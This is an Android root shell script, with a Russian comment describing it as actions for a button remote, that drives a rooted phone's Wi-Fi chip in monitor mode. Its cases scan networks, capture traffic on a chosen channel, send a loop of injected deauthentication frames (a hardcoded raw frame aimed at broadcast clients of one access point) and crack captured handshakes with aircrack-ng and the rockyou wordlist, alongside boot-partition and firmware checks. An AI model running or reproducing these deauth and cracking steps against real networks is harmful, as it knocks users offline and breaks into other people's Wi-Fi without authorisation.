#!/system/bin/sh
# s10ctl — действия для кнопочного пульта (запускать от root)
BIN=/data/local/tmp/wlcmon2
W=/data/local/tmp
case "$1" in
  scan)
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN scanall
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ;;
  capture)
    BSSID="$2"; CH="$3"; SECS="${4:-60}"; OUT="${5:-$W/cap.pcap}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN sdump "$SECS" "$OUT" "$CH" 2>&1 | tail -2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ls -la "$OUT"
    ;;
  deauth)
    BSSID="$2"; N="${3:-20}"
    for i in $(seq 1 "$N"); do
      $BIN inject "c00000000000ffffffffffff889e968ac70e889e968ac70e00000700" >/dev/null 2>&1
      sleep 0.1
    done
    echo "deauth sent: $N"
    ;;
  crack)
    CAP="$2"; BSSID="$3"
    /system/bin/aircrack-ng -w "$W/rockyou.txt" -b "$BSSID" "$CAP" 2>&1 | tail -20
    ;;
  bootcheck2)
    dd if=/dev/block/by-name/boot bs=1 count=8 2>/dev/null | od -An -c
    dd if=/dev/block/by-name/boot bs=1 skip=4096 count=16 2>/dev/null | od -An -tx1
    ;;
  bootcheck)
    dd if=/dev/block/by-name/boot bs=1 skip=12139792 count=4 2>/dev/null | od -An -tx1
    ;;
  dbg)
    dmesg 2>/dev/null | grep -iE 'monitor|802.11|trap' | tail -6
    ;;
  monoff)
    /system/bin/cmd wifi set-wifi-enabled disabled 2>&1 | head -2
    sleep 3
    /system/bin/ip link set wlan0 up 2>&1 | head -2
    $BIN sdump 6 /data/local/tmp/m1.pcap 11
    ls -la /data/local/tmp/m1.pcap
    ;;
  helpwifi)
    /system/bin/cmd wifi help 2>&1 | head -40
    ;;
  sys)
    id; cat /proc/self/status 2>/dev/null | grep -E 'CapEff|CapBnd'; cat /proc/self/attr/current
    ;;
  fw)
    cat /sys/module/dhd/parameters/firmware_path 2>&1; echo; cat /sys/module/dhd/parameters/info_string 2>&1 | tail -2
    ;;
  *)
    echo "usage: s10ctl scan|capture|deauth|crack"
    ;;
esac
